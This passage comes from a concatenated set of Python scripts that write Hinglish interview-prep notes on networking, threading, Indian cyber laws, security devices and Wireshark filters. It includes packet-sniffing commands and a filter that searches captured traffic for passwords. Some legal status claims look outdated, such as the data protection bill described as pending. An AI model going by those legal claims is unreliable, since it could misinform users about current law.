- **WPA3**: Latest, strongest security

**Attacks**:
- Evil Twin
- Rogue AP
- WPA cracking (aircrack-ng)

---

## 🔷 Network Troubleshooting

### Common Commands:

```bash
# IP configuration check
ipconfig          # Windows
ifconfig/ip addr  # Linux

# Connectivity test
ping google.com

# Route trace
tracert google.com    # Windows
traceroute google.com # Linux

# DNS lookup
nslookup google.com
dig google.com

# Network connections
netstat -an       # All connections
ss -tuln          # Listening ports

# ARP table
arp -a

# Route table
route print       # Windows
ip route          # Linux
```

### Troubleshooting Steps:

1. **Physical Layer Check**:
   - Cables connected?
   - LEDs blinking?
   - Power on?

2. **IP Configuration**:
   - Valid IP?
   - Correct subnet mask?
   - Gateway reachable?

3. **Connectivity**:
   - Local ping works?
   - Gateway ping works?
   - External ping works?

4. **DNS Resolution**:
   - nslookup works?
   - Try IP directly?

5. **Application**:
   - Port open?
   - Service running?
   - Firewall blocking?

---

## 🔷 Network Strength Check Tools

### 1. WiFi Signal Strength:

```bash
# Linux (wavemon)
sudo wavemon

# Windows
netsh wlan show interfaces
```

**Signal Levels**:
- -30 dBm: Excellent
- -50 dBm: Good
- -70 dBm: Fair
- -90 dBm: Poor

### 2. Bandwidth Testing:

**Tools**:
- **Speedtest**: Fast.com, Speedtest.net
- **iperf**: Command line bandwidth test
- **nload**: Real-time bandwidth monitor

```bash
# iperf server
iperf -s

# iperf client
iperf -c server_ip
```

### 3. Network Monitoring:

**Tools**:
- **Wireshark**: Packet capture
- **tcpdump**: Command line capture
- **nload**: Bandwidth monitor
- **iftop**: Connection monitor
- **nethogs**: Per-process bandwidth

```bash
# tcpdump basics
sudo tcpdump -i eth0
sudo tcpdump -i eth0 port 80
sudo tcpdump -i eth0 host 192.168.1.1
```

---

## 🔷 Networking Interview Questions & Answers

### Q1: TCP aur UDP me kya difference hai?
**Answer**:

| Feature | TCP | UDP |
|---------|-----|-----|
| Connection | Connection-oriented | Connectionless |
| Reliability | Reliable (ACK) | Unreliable |
| Order | Ordered delivery | No order guarantee |
| Speed | Slower | Faster |
| Header Size | 20-60 bytes | 8 bytes |
| Use Case | HTTP, FTP, SSH | DNS, VoIP, Streaming |

### Q2: ARP protocol kaise kaam karta hai?
**Answer**:
1. Device ko IP address ka MAC address chahiye
2. ARP request broadcast karta hai: "Who has 192.168.1.1?"
3. Target device ARP reply bhejta hai: "I have 192.168.1.1, MAC is XX:XX:XX:XX:XX:XX"
4. Requesting device ARP cache me store karta hai

### Q3: NAT kya hai aur kaise kaam karta hai?
**Answer**:
**NAT (Network Address Translation)** private IPs ko public IP me convert karta hai.

**Types**:
- **Static NAT**: 1-to-1 mapping
- **Dynamic NAT**: Pool se assign
- **PAT/NAPT**: Port-based, multiple devices 1 public IP

**Process**:
- Outbound: Source IP+Port translate
- Inbound: Destination IP+Port reverse translate
- Connection table maintain hoti hai

### Q4: Subnetting kya hai aur kyu karte hai?
**Answer**:
**Subnetting** large network ko smaller networks (subnets) me divide karna hai.

**Benefits**:
- Security (broadcast domain isolation)
- Performance (reduce congestion)
- Organization (department-wise)
- IP conservation

**Example**: 192.168.1.0/24 ko do /25 subnets me divide:
- 192.168.1.0/25 (0-127)
- 192.168.1.128/25 (128-255)

### Q5: VLAN kya hai aur kyu use hota hai?
**Answer**:
**VLAN (Virtual LAN)** logical network segmentation hai same physical infrastructure pe.

**Benefits**:
- Security (isolation)
- Cost saving (less hardware)
- Flexibility (easy reconfiguration)
- Performance (broadcast control)

**Types**:
- Default VLAN (1)
- Data VLAN
- Voice VLAN
- Management VLAN
- Native VLAN

---

"""

with open('/mnt/kimi/output/Interview_Preparation_Part6.md', 'w', encoding='utf-8') as f:
    f.write(content6)

print("Part 6 created successfully!")

---

## 16. Kimi/7.md

Source: Kimi/7.md


content7 = """# 7. THREADING & MULTITHREADING

## 🔷 Threading Kya Hai?

**Threading** ek programming technique hai jisme ek program ke andar multiple threads (lightweight processes) simultaneously run karte hain. Har thread independent task execute kar sakta hai.

### Real Life Example:
Socho tum ek restaurant me ho aur ek hi waiter hai. Wo pehle order leta hai, kitchen me jaata hai, khana banne ka wait karta hai, phir serve karta hai, phir bill deta hai. **Ye single-threaded hai** - ek time pe ek kaam.

Ab imagine karo 4 waiters hain:
- **Waiter 1**: Orders leta hai
- **Waiter 2**: Kitchen se khana laata hai
- **Waiter 3**: Serve karta hai
- **Waiter 4**: Bill handle karta hai

**Ye multi-threading hai** - multiple kaam simultaneously ho rahe hain!

---

## 🔷 Thread Kyu Use Hota Hai?

1. **Responsiveness**: UI freeze nahi hota
2. **Performance**: Multiple tasks parallel me
3. **Resource Sharing**: Same memory space use karna
4. **Efficiency**: CPU utilization better hota hai
5. **Scalability**: Complex applications handle karna

---

## 🔷 Process vs Thread

| Feature | Process | Thread |
|---------|---------|--------|
| **Memory** | Separate memory space | Shared memory space |
| **Weight** | Heavyweight | Lightweight |
| **Communication** | IPC (complex) | Direct (easy) |
| **Creation Time** | Slow | Fast |
| **Isolation** | High (secure) | Low (shared data) |
| **Crash Impact** | Only that process | Whole process |

### Visual Representation:
```
PROCESS (Heavyweight)
├─ Code Segment
├─ Data Segment
├─ Heap
└─ Stack

THREAD (Lightweight)
├─ Thread ID
├─ Program Counter
├─ Register Set
└─ Stack (Private)

MULTI-THREADED PROCESS
┌─────────────────────────┐
│        Process          │
│  ┌─────────────────┐    │
│  │  Shared Memory  │    │
│  │  (Code, Data)   │    │
│  └─────────────────┘    │
│  ┌─────┐ ┌─────┐ ┌────┐ │
│  │Stack│ │Stack│ │Stack│ │
│  │ T1  │ │ T2  │ │ T3 │ │
│  └─────┘ └─────┘ └────┘ │
└─────────────────────────┘
```

---

## 🔷 Multithreading Kya Hai?

**Multithreading** ek program ke andar multiple threads simultaneously execute karna hai. Ye true parallelism achieve karta hai multi-core processors pe.

### Types of Multithreading:

#### 1. User-Level Threads
- **Managed by**: User-level library
- **Kernel awareness**: No
- **Advantage**: Fast context switch
- **Disadvantage**: Blocking call pura process block kar deta hai

#### 2. Kernel-Level Threads
- **Managed by**: Operating System
- **Kernel awareness**: Yes
- **Advantage**: True parallelism
- **Disadvantage**: Slower context switch

#### 3. Hybrid Threads
- **Combination**: User + Kernel level
- **Mapping**: Many-to-many
- **Best of both worlds**

---

## 🔷 Python Me Threading

### Basic Thread Creation:

```python
import threading
import time

# Function jo thread me run hoga
def worker_task(task_id):
    print(f"Task {task_id} started")
    time.sleep(2)  # Simulate work
    print(f"Task {task_id} completed")

# Thread create karna
thread1 = threading.Thread(target=worker_task, args=(1,))
thread2 = threading.Thread(target=worker_task, args=(2,))

# Thread start karna
thread1.start()
thread2.start()

# Wait for completion
thread1.join()
thread2.join()

print("All tasks completed!")
```

### Thread Class Inheritance:

```python
import threading

class MyThread(threading.Thread):
    def __init__(self, task_id):
        super().__init__()
        self.task_id = task_id
    
    def run(self):
        print(f"Thread {self.task_id} is running")
        # Task logic here

# Usage
thread = MyThread(1)
thread.start()
thread.join()
```

---

## 🔷 Thread Synchronization

### Problem: Race Condition

```python
import threading

counter = 0

def increment():
    global counter
    for _ in range(100000):
        # Read → Modify → Write (Not atomic!)
        counter += 1

threads = []
for i in range(10):
    t = threading.Thread(target=increment)
    threads.append(t)
    t.start()

for t in threads:
    t.join()

print(f"Expected: 1000000, Got: {counter}")
# Output unpredictable due to race condition!
```

### Solution 1: Lock (Mutex)

```python
import threading

counter = 0
lock = threading.Lock()

def increment():
    global counter
    for _ in range(100000):
        lock.acquire()  # Lock lena
        counter += 1
        lock.release()  # Lock chhodna
        
        # OR use context manager
        # with lock:
        #     counter += 1

threads = []
for i in range(10):
    t = threading.Thread(target=increment)
    threads.append(t)
    t.start()

for t in threads:
    t.join()

print(f"Result: {counter}")  # Correct: 1000000
```

### Solution 2: RLock (Reentrant Lock)

```python
import threading

rlock = threading.RLock()

def outer():
    with rlock:
        print("Outer lock acquired")
        inner()  # Same thread can acquire again

def inner():
    with rlock:
        print("Inner lock acquired")

# Same thread multiple baar lock le sakta hai
```

### Solution 3: Semaphore

```python
import threading
import time

# Max 3 threads simultaneously
semaphore = threading.Semaphore(3)

def limited_resource(task_id):
    with semaphore:
        print(f"Task {task_id} accessing resource")
        time.sleep(2)
        print(f"Task {task_id} releasing resource")

threads = []
for i in range(10):
    t = threading.Thread(target=limited_resource, args=(i,))
    threads.append(t)
    t.start()
```

### Solution 4: Condition Variable

```python
import threading
import time

condition = threading.Condition()
item = None

def producer():
    global item
    for i in range(5):
        with condition:
            item = f"Item-{i}"
            print(f"Produced: {item}")
            condition.notify()  # Consumer ko notify
        time.sleep(1)

def consumer():
    global item
    for i in range(5):
        with condition:
            condition.wait()  # Wait for notification
            print(f"Consumed: {item}")

producer_thread = threading.Thread(target=producer)
consumer_thread = threading.Thread(target=consumer)

consumer_thread.start()
producer_thread.start()

producer_thread.join()
consumer_thread.join()
```

---

## 🔷 Thread Pool

### Using concurrent.futures:

```python
from concurrent.futures import ThreadPoolExecutor
import time

def task(n):
    time.sleep(1)
    return n * n

# Thread pool with 5 workers
with ThreadPoolExecutor(max_workers=5) as executor:
    # Submit single task
    future = executor.submit(task, 5)
    result = future.result()
    print(f"Result: {result}")
    
    # Map multiple tasks
    numbers = [1, 2, 3, 4, 5]
    results = executor.map(task, numbers)
    print(f"Results: {list(results)}")
```

---

## 🔷 GIL (Global Interpreter Lock)

### Kya Hai:
**GIL** Python ka ek mutex hai jo ensure karta hai ki ek time pe sirf ek thread Python bytecode execute kare.

### Kyu Hai:
- Memory management (reference counting) ke liye
- C extension compatibility
- Single-threaded performance

### Impact:
- **CPU-bound tasks**: Multithreading ineffective
- **I/O-bound tasks**: Multithreading useful (GIL release during I/O)

### Solutions for CPU-bound:
1. **Multiprocessing**: Separate processes, separate GIL
2. **C extensions**: NumPy, etc.
3. **Other implementations**: Jython, IronPython

```python
# For CPU-bound, use multiprocessing
from multiprocessing import Pool

def cpu_intensive(n):
    return sum(i * i for i in range(n))

if __name__ == "__main__":
    with Pool(4) as pool:
        results = pool.map(cpu_intensive, [1000000, 2000000, 3000000])
        print(results)
```

---

## 🔷 Threading Interview Questions & Answers

### Q1: Threading aur Multiprocessing me kya difference hai?
**Answer**:
- **Threading**: Same process, shared memory, GIL limitations, good for I/O-bound
- **Multiprocessing**: Separate processes, separate memory, no GIL, good for CPU-bound
- **Use Case**: I/O operations (network, file) → Threading; Heavy computation → Multiprocessing

### Q2: Race condition kya hai aur kaise avoid karte hai?
**Answer**:
**Race condition** tab hota hai jab multiple threads same resource ko simultaneously access karte hain aur result unpredictable hota hai.

**Solutions**:
1. Locks (Mutex)
2. Semaphores
3. Atomic operations
4. Thread-safe data structures
5. Message passing (avoid shared state)

### Q3: Deadlock kya hai aur kaise avoid karte hai?
**Answer**:
**Deadlock** situation jisme do threads ek doosre ka wait kar rahe hain.

**Conditions** (Coffman conditions):
1. Mutual Exclusion
2. Hold and Wait
3. No Preemption
4. Circular Wait

**Prevention**:
1. Lock ordering (har thread same order me locks le)
2. Try-lock (timeout ke saath)
3. Lock hierarchy
4. Avoid nested locks

### Q4: Python me GIL kyu hai aur iska workaround kya hai?
**Answer**:
**GIL** memory management ke liye hai (reference counting thread-safe rakhne ke liye).

**Workarounds**:
1. Multiprocessing use karo
2. C extensions use karo (NumPy)
3. Asyncio use karo (single-threaded concurrency)
4. Other Python implementations (Jython)

### Q5: Daemon thread kya hota hai?
**Answer**:
**Daemon thread** background thread hai jo main thread exit hone pe automatically terminate ho jaati hai.

**Use Case**: Monitoring, cleanup tasks, background services

```python
thread = threading.Thread(target=background_task)
thread.daemon = True  # Set as daemon
thread.start()
```

---

"""

with open('/mnt/kimi/output/Interview_Preparation_Part7.md', 'w', encoding='utf-8') as f:
    f.write(content7)

print("Part 7 created successfully!")

---

## 17. Kimi/8.md

Source: Kimi/8.md


content8 = """# 8. CYBER LAWS

## 🔷 Cyber Law Kya Hai?

**Cyber Law** (Internet Law ya Digital Law) wo laws hain jo internet, computer networks, aur digital information se related crimes aur issues ko handle karte hain. Ye traditional laws ka digital extension hai.

### Real Life Example:
Socho koi tumhari photo bina permission ke internet pe daal de. Traditional law me iska koi specific provision nahi hai. **Cyber law** aise cases handle karti hai - digital defamation, privacy rights, etc.

---

## 🔷 Cyber Law Kyu Important Hai?

1. **Digital Crime Prevention**: Online fraud, hacking rokna
2. **Privacy Protection**: Personal data ki security
3. **Intellectual Property**: Digital content ka copyright
4. **E-Commerce Security**: Online transactions safe karna
5. **Jurisdiction**: Cross-border crimes handle karna
6. **Evidence**: Digital evidence admissibility

---

## 🔷 India Ke Major Cyber Laws

### 1. Information Technology Act, 2000 (IT Act)

**Overview**: India ka primary cyber law jo electronic transactions aur cyber crimes regulate karta hai.

**Key Sections**:

#### Section 43: Penalty for Damage to Computer System
- Computer ko damage karna
- Data delete/corrupt karna
- Virus introduce karna
- Denial of Service
- **Penalty**: Compensation upto ₹1 crore

#### Section 66: Computer Related Offences
- Section 43 ki offenses dishonestly ya fraudulently commit karna
- **Penalty**: Upto 3 years imprisonment + Fine

#### Section 66A: Sending Offensive Messages (Struck Down)
- Offensive messages bhejna (2015 me Supreme Court ne strike down kiya - unconstitutional)

#### Section 66B: Dishonestly Receiving Stolen Computer Resource
- Chori ka data/device receive karna
- **Penalty**: Upto 3 years + Fine

#### Section 66C: Identity Theft
- Kisi aur ki identity use karna
- Password, digital signature theft
- **Penalty**: Upto 3 years + ₹1 lakh fine

#### Section 66D: Cheating by Personation
- Fake identity se cheating
- **Penalty**: Upto 3 years + ₹1 lakh fine

#### Section 66E: Violation of Privacy
- Private area capture karna bina consent
- Image/video distribute karna
- **Penalty**: Upto 3 years + ₹2 lakh fine

#### Section 66F: Cyber Terrorism
- Sovereignty, integrity, security threaten karna
- Critical infrastructure attack
- **Penalty**: Life imprisonment

#### Section 67: Publishing Obscene Material
- Obscene content publish karna
- **First conviction**: Upto 3 years + ₹5 lakh fine
- **Second conviction**: Upto 5 years + ₹10 lakh fine

#### Section 67A: Publishing Sexually Explicit Material
- Sexually explicit acts show karna
- **First conviction**: Upto 5 years + ₹10 lakh fine
- **Second conviction**: Upto 7 years + ₹10 lakh fine

#### Section 67B: Child Pornography
- Children sexually explicit material
- **Penalty**: Upto 5 years + ₹10 lakh fine (first)
- **Second**: Upto 7 years + ₹10 lakh fine

#### Section 69: Government Power to Intercept
- Government computer resources monitor kar sakti hai
- National security, public order ke liye

#### Section 70: Protected System
- Critical infrastructure declare karna
- Unauthorized access: Imprisonment upto 10 years + Fine

---

### 2. Indian Penal Code (IPC) Provisions

#### Section 292: Sale of Obscene Books
- Obscene material sale/distribution

#### Section 354C: Voyeurism
- Women ko observe karna private acts me
- Image capture karna
- **Penalty**: Upto 3 years (first), 7 years (second)

#### Section 354D: Stalking
- Physical ya cyber stalking
- **Penalty**: Upto 3 years (first), 5 years (second)

#### Section 419: Cheating by Personation
- Fake identity se cheating
- **Penalty**: Upto 3 years + Fine

#### Section 420: Cheating
- Dishonest inducement
- **Penalty**: Upto 7 years + Fine

#### Section 463: Forgery
- Electronic records forge karna
- **Penalty**: Upto 2 years + Fine

#### Section 464: Making False Documents
- False electronic record banana

#### Section 465: Punishment for Forgery
- **Penalty**: Upto 2 years + Fine

#### Section 468: Forgery for Cheating
- Cheating ke liye forgery
- **Penalty**: Upto 7 years + Fine

#### Section 469: Forgery to Harm Reputation
- **Penalty**: Upto 3 years + Fine

---

### 3. Copyright Act, 1957

**Digital Application**:
- Software piracy illegal
- Unauthorized copying/distribution
- **Penalty**: Imprisonment 6 months - 3 years + ₹50,000 - ₹2 lakh fine

---

### 4. Personal Data Protection Bill (Pending)

**Key Features**:
- Personal data processing ke rules
- Consent requirement
- Data localization
- Data Protection Authority
- Heavy penalties for violations

---

## 🔷 International Cyber Laws

### 1. GDPR (General Data Protection Regulation) - EU

**Applicability**: EU citizens ka data process karne wale

**Key Rights**:
- Right to Access
- Right to Rectification
- Right to Erasure (Right to be Forgotten)
- Right to Restrict Processing
- Right to Data Portability
- Right to Object

**Penalties**:
- Upto €20 million ya 4% of global turnover

### 2. Computer Fraud and Abuse Act (CFAA) - USA

**Covered Acts**:
- Unauthorized computer access
- Data theft
- Fraud
- Damage to computers
- Password trafficking

**Penalties**:
- Upto 20 years imprisonment for serious offenses

### 3. Convention on Cybercrime (Budapest Convention)

**First international treaty** on cybercrime

**Offenses**:
- Illegal access
- Illegal interception
- Data interference
- System interference
- Misuse of devices
- Computer-related fraud
- Child pornography
- Copyright infringement

---

## 🔷 Types of Cyber Crimes

### 1. Against Individuals:
- Identity theft
- Online harassment/stalking
- Privacy violation
- Defamation
- Phishing

### 2. Against Property:
- Hacking
- Virus/worms
- DoS/DDoS attacks
- Intellectual property theft

### 3. Against Government:
- Cyber terrorism
- Critical infrastructure attacks
- Unauthorized access to government systems
- Data theft from government

### 4. Against Society:
- Child pornography
- Online gambling
- Trafficking
- Financial crimes

---

## 🔷 Cyber Crime Reporting in India

### Reporting Channels:

1. **National Cyber Crime Reporting Portal**
   - Website: cybercrime.gov.in
   - 24x7 helpline: 1930

2. **Local Police Station**
   - FIR file kar sakte hain

3. **CERT-In**
   - Website: cert-in.org.in
   - Security incidents report karna

4. **Social Media Platforms**
   - Har platform pe reporting mechanism

---

## 🔷 Cyber Laws Interview Questions & Answers

### Q1: IT Act 2000 me Section 66 aur Section 43 me kya difference hai?
**Answer**:
- **Section 43**: Civil offense, compensation based, anyone file kar sakta hai, no imprisonment
- **Section 66**: Criminal offense, dishonest intent required, imprisonment upto 3 years, police/Court involved

### Q2: Cyber terrorism ke liye IT Act me kya provision hai?
**Answer**:
**Section 66F**: Cyber terrorism
- Intent: Threaten unity, integrity, security of India
- Acts: Unauthorized access, introducing contaminants
- Target: Critical infrastructure, sensitive data
- **Penalty**: Life imprisonment

### Q3: GDPR aur Indian data protection laws me kya difference hai?
**Answer**:
- **GDPR**: Implemented, strict, heavy penalties, global reach
- **India**: Personal Data Protection Bill pending, IT Act me limited provisions (Section 43A - compensation for negligence), SPDI Rules 2011

### Q4: Digital evidence admissible hai kya? Kaise?
**Answer**:
**Haan, admissible hai.**

**IT Act Section 65B**: Electronic evidence admissibility
- Certificate required
- Computer output conditions
- Hash values preservation
- Chain of custody maintain karna

**Section 45 of Indian Evidence Act**: Electronic records as documents

### Q5: Social media pe fake news spread karne ke liye kya sections apply hote hai?
**Answer**:
1. **IPC 505**: Statements conducing public mischief
2. **IPC 153A**: Promoting enmity between groups
3. **IPC 295A**: Deliberate religious feelings hurt karna
4. **IT Act provisions**: Depending on content type
5. **Disaster Management Act**: Pandemic misinformation

---

"""

with open('/mnt/kimi/output/Interview_Preparation_Part8.md', 'w', encoding='utf-8') as f:
    f.write(content8)

print("Part 8 created successfully!")

---

## 18. Kimi/9.md

Source: Kimi/9.md


content9 = """# 9. SECURITY DEVICES & CONCEPTS

## 🔷 Firewall Kya Hai?

**Firewall** ek network security device hai jo incoming aur outgoing network traffic monitor aur filter karti hai based on predefined security rules.

### Real Life Example:
Socho tumhare ghar me ek security guard hai gate pe. Wo har aane-jaane wale ko check karta hai:
- **Known person** → Allow
- **Unknown suspicious** → Block
- **Delivery** → Check package, then allow
- **Specific time** → Different rules

**Firewall bhi waise hi kaam karta hai** - har packet check karta hai, rules match karta hai, allow/block decision leta hai!

---

## 🔷 Firewall Kyu Use Hota Hai?

1. **Access Control**: Unauthorized access rokna
2. **Traffic Filtering**: Malicious traffic block karna
3. **Logging**: Network activity monitor karna
4. **NAT**: Private IPs hide karna
5. **VPN**: Secure remote access
6. **Application Control**: Specific apps allow/block

---

## 🔷 Types of Firewalls

### 1. Packet Filtering Firewall (Layer 3/4)

**Kya Hai**: Individual packets check karta hai based on:
- Source/Destination IP
- Source/Destination Port
- Protocol (TCP/UDP/ICMP)

**Pros**: Fast, inexpensive
**Cons**: No state awareness, no content inspection

**Example Rules**:
```
ALLOW TCP FROM ANY TO 192.168.1.10 PORT 80
DENY TCP FROM ANY TO 192.168.1.0/24 PORT 22
ALLOW UDP FROM 192.168.1.0/24 TO ANY PORT 53
```

---

### 2. Stateful Inspection Firewall

**Kya Hai**: Connection state track karta hai. Packet context me check karta hai.

**State Table**:
```
Connection ID | Source | Destination | State
1             | A:1234 | B:80        | ESTABLISHED
2             | C:5678 | D:443       | SYN_SENT
```

**Pros**: Better security, connection awareness
**Cons**: More resource intensive

---

### 3. Application Layer Firewall (Proxy Firewall)

**Kya Hai**: Layer 7 pe kaam karta hai. Actual application data inspect karta hai.

**Types**:
- **HTTP Proxy**: Web traffic inspection
- **SMTP Proxy**: Email filtering
- **FTP Proxy**: File transfer control

**Pros**: Deep inspection, content filtering
**Cons**: Slower, complex configuration

---

### 4. Next-Generation Firewall (NGFW)

**Features**:
- Deep Packet Inspection (DPI)
- Intrusion Prevention System (IPS)
- Application awareness
- User identity management
- Threat intelligence integration

**Examples**: Palo Alto, Fortinet, Cisco ASA

---

## 🔷 IDS vs IPS

### IDS (Intrusion Detection System)

**Kya Hai**: Network ya host pe suspicious activity detect karta hai aur alert karta hai.

**Types**:
- **NIDS**: Network-based (entire network monitor)
- **HIDS**: Host-based (single device monitor)

**Detection Methods**:
1. **Signature-based**: Known attack patterns match
2. **Anomaly-based**: Normal behavior se deviation
3. **Policy-based**: Defined policy violations

**Action**: Alert only (passive)

---

### IPS (Intrusion Prevention System)

**Kya Hai**: IDS ki tarah detect karta hai + active action leta hai.

**Actions**:
- Drop malicious packets
- Reset connections
- Block source IP
- Alert administrators

**Types**:
- **NIPS**: Network IPS
- **HIPS**: Host IPS

---

### IDS vs IPS Comparison:

| Feature | IDS | IPS |
|---------|-----|-----|
| Detection | Yes | Yes |
| Prevention | No | Yes |
| Position | Out-of-band | In-line |
| Latency | None | Some |
| Risk | False positives less critical | Can block legitimate traffic |

---

## 🔷 Router

**Kya Hai**: Different networks ko connect karta hai. Layer 3 device.

**Functions**:
1. **Path Determination**: Best route choose karna
2. **Packet Forwarding**: Data bhejna
3. **Routing Table**: Route information store
4. **Inter-VLAN Routing**: VLANs ke beech communication
5. **NAT**: IP address translation

**Routing Protocols**:
- **Static**: Manually configured
- **Dynamic**: 
  - IGP (Interior): RIP, OSPF, EIGRP
  - EGP (Exterior): BGP

**Security Features**:
- Access Control Lists (ACLs)
- VPN termination
- Firewall features
- DHCP snooping

---

## 🔷 Switch

**Kya Hai**: Same network ke devices ko connect karta hai. Layer 2 device.

**Types**:
1. **Unmanaged**: Plug-and-play, no configuration
2. **Managed**: VLANs, QoS, monitoring
3. **Layer 2**: MAC address based switching
4. **Layer 3**: IP routing capability

**Security Features**:
- **Port Security**: MAC address limit
- **VLANs**: Network segmentation
- **DHCP Snooping**: Rogue DHCP prevention
- **Dynamic ARP Inspection**: ARP spoofing prevention
- **Private VLANs**: Isolation

---

## 🔷 Hub

**Kya Hai**: Simple Layer 1 device jo incoming signal sab ports pe broadcast karta hai.

**Problem**: 
- No intelligence
- Collisions (CSMA/CD)
- Security risk (all traffic visible)
- Half-duplex only

**Status**: Obsolete, replaced by switches

---

## 🔷 Wireless Access Point (WAP)

**Kya Hai**: Wireless devices ko wired network se connect karta hai.

**Security Protocols Evolution**:

### WEP (Wired Equivalent Privacy)
- **Encryption**: RC4
- **Key**: 40/104-bit
- **Status**: Broken, cracked in minutes
- **Issue**: Static keys, weak IV

### WPA (WiFi Protected Access)
- **Encryption**: TKIP (Temporal Key Integrity Protocol)
- **Authentication**: 802.1X (Enterprise) ya PSK (Personal)
- **Status**: Deprecated, vulnerabilities found

### WPA2
- **Encryption**: AES-CCMP
- **Authentication**: 802.1X ya PSK
- **Status**: Current standard, secure when configured properly

### WPA3
- **Encryption**: AES-128/192/256
- **Features**: 
  - SAE (Simultaneous Authentication of Equals) - replaces PSK
  - Forward secrecy
  - Protected Management Frames
- **Status**: Latest, most secure

---

## 🔷 Common Security Rules & Policies

### 1. Least Privilege Principle
**Rule**: User ko sirf wohi access do jo zaroori hai.

**Example**: Developer ko production database ka read-only access, admin ko full access.

### 2. Defense in Depth
**Rule**: Multiple security layers implement karo.

**Layers**:
- Physical security
- Network security
- Application security
- Data security

### 3. Separation of Duties
**Rule**: Critical tasks split karo among multiple people.

**Example**: Developer code deploy nahi kar sakta, approval required.

### 4. Need to Know
**Rule**: Sensitive information sirf authorized logon ko.

### 5. Zero Trust
**Rule**: Trust no one, verify everything.
- Never trust, always verify
- Assume breach
- Least privilege access

---

## 🔷 Security Zones

### DMZ (Demilitarized Zone)

**Kya Hai**: Internal network aur external network ke beech zone.

**Purpose**: Public-facing servers ko isolate karna.

**Structure**:
```
Internet → Firewall → DMZ (Web, Mail, DNS) → Firewall → Internal Network
```

**DMZ Servers**:
- Web servers
- Mail servers
- DNS servers
- FTP servers

---

## 🔷 VPN (Virtual Private Network)

**Kya Hai**: Public network (internet) pe private secure connection.

**Types**:

### 1. Site-to-Site VPN
- Two networks connect karna
- Branch office to HQ
- Always-on

### 2. Remote Access VPN
- Individual users connect karte hain
- Client software required
- On-demand

**Protocols**:
- **IPsec**: Network layer, site-to-site
- **SSL/TLS**: Application layer, remote access
- **L2TP/IPsec**: Tunneling
- **WireGuard**: Modern, fast, secure

---

## 🔷 Security Interview Questions & Answers

### Q1: Firewall aur IDS me kya difference hai?
**Answer**:
- **Firewall**: Access control, allows/blocks based on rules, Layer 3/4 primarily
- **IDS**: Detection only, alerts on suspicious activity, Layer 3-7
- **IPS**: Firewall + IDS, detection + prevention, inline

### Q2: Stateful aur Stateless firewall me kya difference hai?
**Answer**:
- **Stateless**: Individual packets check, no context, faster, less secure
- **Stateful**: Connection state track karta hai, context-aware, slower, more secure

### Q3: WPA2 me Personal aur Enterprise mode me kya difference hai?
**Answer**:
- **WPA2-Personal (PSK)**: Pre-shared key, home use, single password
- **WPA2-Enterprise (802.1X)**: RADIUS server, individual credentials, corporate use, per-user authentication

### Q4: DMZ kyu use hota hai?
**Answer**:
DMZ public-facing servers ko internal network se isolate karta hai. Agar DMZ server compromise hota hai, attacker internal network pe directly nahi pahunch sakta. Extra security layer provide karta hai.

### Q5: Zero Trust architecture kya hai?
**Answer**:
Zero Trust model me koi bhi request (internal ya external) by default untrusted hoti hai. Har request verify hoti hai:
- Identity verification
- Device health check
- Least privilege access
- Continuous monitoring
- Assume breach mentality

---

"""

with open('/mnt/kimi/output/Interview_Preparation_Part9.md', 'w', encoding='utf-8') as f:
    f.write(content9)

print("Part 9 created successfully!")

---

## 19. Kimi/10.md

Source: Kimi/10.md


content10 = """# 10. WIRESHARK - COMPLETE GUIDE

## 🔷 Wireshark Kya Hai?

**Wireshark** ek open-source network protocol analyzer (packet sniffer) hai jo network traffic capture aur analyze karne ke liye use hota hai. Ye "network ka microscope" hai.

### Real Life Example:
Socho tum ek detective ho aur crime scene pe blood samples collect kar rahe ho. Microscope se dekh ke tumhe pata chalta hai:
- Blood type kya hai
- DNA kya hai
- Koi poison hai ya nahi

**Wireshark bhi waise hi kaam karta hai** - network ke "blood samples" (packets) collect karta hai aur "microscope" se analyze karta hai ki kya ho raha hai!

---

## 🔷 Wireshark Kyu Use Hota Hai?

1. **Network Troubleshooting**: Problems diagnose karna
2. **Security Analysis**: Suspicious traffic detect karna
3. **Protocol Analysis**: Communication samajhna
4. **Performance Tuning**: Bottlenecks identify karna
5. **Learning**: Protocols kaise kaam karte hain
6. **Compliance**: Network monitoring

---

## 🔷 Wireshark Kaise Kaam Karta Hai?

### Working Process:

1. **Capture**: Network interface se raw packets capture
2. **Dissection**: Packets ko layers me dissect karna
3. **Analysis**: Protocol information display karna
4. **Filtering**: Specific traffic dhoondhna
5. **Export**: Data save/export karna

### Packet Journey in Wireshark:
```
Raw Packet → Dissector → Protocol Tree → Display Filter → GUI Display
```

---

## 🔷 Wireshark Installation & Setup

### Linux:
```bash
sudo apt update
sudo apt install wireshark
sudo usermod -aG wireshark $USER
# Logout and login again
```

### Windows/Mac:
- Official website se download: wireshark.org
- Installer run karo
- WinPcap/Npcap install karo (Windows)

### Interface Selection:
1. Wireshark open karo
2. Available interfaces list dikhegi
3. Correct interface select karo:
   - **eth0/wlan0**: Physical interfaces
   - **any**: All interfaces
   - **lo**: Loopback (localhost)

---

## 🔷 Basic Wireshark Usage

### 1. Starting Capture

```
1. Interface select karo (e.g., eth0)
2. Blue shark fin button click karo (Start Capture)
3. Traffic automatically capture hone lagega
4. Red square button se stop karo
```

### 2. Three Pane Layout

```
┌──────────────────────────────────────────┐
│ Packet List Pane (Summary)               │
│ No. Time Source Dest Protocol Info       │
├──────────────────────────────────────────┤
│ Packet Details Pane (Protocol Tree)      │
│ Frame → Ethernet → IP → TCP → HTTP       │
├──────────────────────────────────────────┤
│ Packet Bytes Pane (Raw Data)             │
│ Hexadecimal + ASCII dump                 │
└──────────────────────────────────────────┘
```

### 3. Color Coding

| Color | Meaning |
|-------|---------|
| Light Purple | TCP |
| Light Blue | UDP |
| Black | Bad checksum/errors |
| Light Green | HTTP |
| Light Yellow | Windows-specific |

---

## 🔷 Display Filters (Important!)

### Basic Filters:

```
# IP address filter
ip.addr == 192.168.1.1
ip.src == 192.168.1.1      # Source only
ip.dst == 192.168.1.1      # Destination only

# Protocol filter
tcp
udp
icmp
http
https (ssl/tls)
dns
arp

# Port filter
tcp.port == 80
tcp.dstport == 443
tcp.srcport == 8080
udp.port == 53

# Combined filters (AND, OR, NOT)
ip.addr == 192.168.1.1 && tcp.port == 80
http || dns
!arp

# String search
tcp contains "password"
http.request.uri contains "admin"
frame contains "GET"
```

### Advanced Filters:

```
# TCP flags
tcp.flags.syn == 1
tcp.flags.fin == 1
tcp.flags.reset == 1
tcp.analysis.flags          # TCP problems

# HTTP specific
http.request
http.response
http.request.method == "GET"
http.request.method == "POST"
http.response.code == 200
http.response.code == 404
http.host == "example.com"

